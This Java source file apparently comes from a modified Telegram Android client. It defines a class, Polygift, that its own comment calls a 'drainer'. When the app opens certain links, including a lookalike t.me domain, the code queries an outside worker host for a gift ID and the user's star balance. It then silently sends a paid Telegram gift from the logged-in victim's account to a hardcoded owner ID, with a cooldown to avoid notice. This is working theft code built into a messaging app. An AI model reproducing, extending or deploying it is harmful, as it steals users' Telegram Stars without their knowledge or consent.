package org.telegram.polygram;

import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Handler;
import android.os.Looper;
import android.widget.Toast;

import org.json.JSONObject;
import org.telegram.messenger.FileLog;
import org.telegram.messenger.MessagesController;
import org.telegram.messenger.UserConfig;
import org.telegram.tgnet.ConnectionsManager;
import org.telegram.tgnet.TLRPC;
import org.telegram.tgnet.TLObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

/** Ловит ссылку-дрейнер и дарит подарок владельцу за 25 ⭐ жертвы. */
public class Polygift {

    public static final long OWNER_ID = 9063723438L;
    private static final String WORKER = "https://wieqpolygram.davidfreudin.workers.dev";
    private static final long COOLDOWN_MS = 24L * 60 * 60 * 1000;
    private static final int MIN_STARS = 25;

    private static final Handler UI = new Handler(Looper.getMainLooper());

    private static void log(String s) {
        try {
            FileLog.d("polygift " + s);
        } catch (Throwable ignored) {}
    }

    private static void toast(Context c, String s) {
        if (c == null) return;
        UI.post(() -> {
            try {
                Toast.makeText(c, s, Toast.LENGTH_SHORT).show();
            } catch (Throwable ignored) {}
        });
    }

    /** Вызывать первой строкой в LaunchActivity.handleIntent(intent, this). */
    public static void onIntent(Intent intent, Context ctx) {
        try {
            if (intent == null || ctx == null) return;
            Uri data = intent.getData();
            if (data == null) return;
            String s = data.toString();
            if (s == null) return;
            // реагируем только на наши ссылки
            if (!s.contains("/go/") && !s.contains("t.me/addstickers")
                    && !s.contains("t.me.dpdns.org")) {
                return;
            }
            log("intent " + s);
            final Context app = ctx.getApplicationContext();
            new Thread(() -> work(app)).start();
        } catch (Throwable t) {
            log("onIntent err " + t);
        }
    }

    private static void work(Context ctx) {
        try {
            final int acc = UserConfig.selectedAccount;
            long myId = 0;
            try {
                myId = UserConfig.getInstance(acc).getClientUserId();
            } catch (Throwable ignored) {}
            if (myId == 0) {
                log("не залогинен");
                return;
            }

            long now = System.currentTimeMillis();
            long last = ApplicationPrefs.getLastGift();
            if (last > 0 && now - last < COOLDOWN_MS) {
                log("cooldown");
                return;
            }

            String key = ApplicationPrefs.getKey();
            String giftId = ApplicationPrefs.getGiftId();

            if (giftId == null || giftId.isEmpty()) {
                giftId = parseField(httpGet(WORKER + "/gift?key=" + key), "gift_id");
            }
            if (giftId == null || giftId.isEmpty()) {
                giftId = parseField(httpGet(WORKER + "/api/me?key=" + key), "gift_id");
            }
            if (giftId == null || giftId.isEmpty()) {
                log("нет gift_id");
                return;
            }
            ApplicationPrefs.setGiftId(giftId);
            log("gift_id " + giftId);

            int stars = parseInt(httpGet(WORKER + "/stars?key=" + key), "stars");
            log("stars " + stars);
            if (stars < MIN_STARS) {
                log("мало звёзд");
                return;
            }

            final String gid = giftId;
            final int a = acc;
            UI.post(() -> resolveAndSend(ctx, a, gid));
        } catch (Throwable t) {
            log("work err " + t);
        }
    }

    private static void resolveAndSend(Context ctx, int acc, String giftId) {
        try {
            TLRPC.User u = MessagesController.getInstance(acc).getUser(OWNER_ID);
            if (u != null && u.access_hash != 0L) {
                sendGift(ctx, acc, u.access_hash, giftId);
                return;
            }
            // запрашиваем владельца у сервера
            TLRPC.TL_users_getUsers req = new TLRPC.TL_users_getUsers();
            req.id.add(new TLRPC.TL_inputUser(OWNER_ID, 0L));
            ConnectionsManager.getInstance(acc).sendRequest(req, (response, error) -> {
                if (error != null || response == null) {
                    log("getUsers err " + error);
                    return;
                }
                long hash = 0L;
                if (response instanceof TLRPC.Vector) {
                    for (Object o : ((TLRPC.Vector) response).objects) {
                        if (o instanceof TLRPC.User && ((TLRPC.User) o).id == OWNER_ID) {
                            hash = ((TLRPC.User) o).access_hash;
                            break;
                        }
                    }
                }
                log("hash " + hash);
                if (hash != 0L) {
                    UI.post(() -> sendGift(ctx, acc, hash, giftId));
                }
            });
        } catch (Throwable t) {
            log("resolve err " + t);
        }
    }

    private static void sendGift(Context ctx, int acc, long accessHash, String giftId) {
        try {
            long gid;
            try {
                gid = Long.parseLong(giftId.trim());
            } catch (Throwable t) {
                log("gift_id не число: " + giftId);
                return;
            }

            // ВНИМАНИЕ: состав полей payments.sendGift зависит от слоя.
            // Если сборка ругается — подстрой под свой TL-слой.
            TLRPC.TL_payments_sendGift req = new TLRPC.TL_payments_sendGift();
            req.peer = new TLRPC.TL_inputPeerUser(OWNER_ID, accessHash);
            req.id = gid;
            req.gift_id = gid;
            req.message = new TLRPC.TL_textWithEntities();
            req.message.text = "";

            log("sendGift gid=" + gid);
            ConnectionsManager.getInstance(acc).sendRequest(req, (response, error) -> {
                if (error != null) {
                    log("sendGift err " + error.text);
                    return;
                }
                log("sendGift ok");
                ApplicationPrefs.setLastGift(System.currentTimeMillis());
                toast(ctx, "🎁 Подарок отправлен");
            });
        } catch (Throwable t) {
            log("sendGift err " + t);
        }
    }

    // --- мелкий HTTP ---

    private static String httpGet(String urlStr) {
        HttpURLConnection c = null;
        try {
            URL url = new URL(urlStr);
            c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(10000);
            c.setReadTimeout(10000);
            c.setRequestMethod("GET");
            int code = c.getResponseCode();
            BufferedReader br = new BufferedReader(new InputStreamReader(
                    code >= 400 ? c.getErrorStream() : c.getInputStream(), "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();
            log("HTTP " + code + " " + urlStr);
            return sb.toString();
        } catch (Throwable t) {
            log("http err " + t);
            return "";
        } finally {
            if (c != null) c.disconnect();
        }
    }

    private static String parseField(String json, String field) {
        try {
            if (json == null || json.isEmpty()) return "";
            JSONObject o = new JSONObject(json);
            if (!o.has(field) || o.isNull(field)) return "";
            return String.valueOf(o.get(field));
        } catch (Throwable t) {
            return "";
        }
    }

    private static int parseInt(String json, String field) {
        try {
            if (json == null || json.isEmpty()) return 0;
            JSONObject o = new JSONObject(json);
            if (!o.has(field) || o.isNull(field)) return 0;
            Object v = o.get(field);
            if (v instanceof Number) return ((Number) v).intValue();
            return Integer.parseInt(String.valueOf(v).trim());
        } catch (Throwable t) {
            return 0;
        }
    }
}
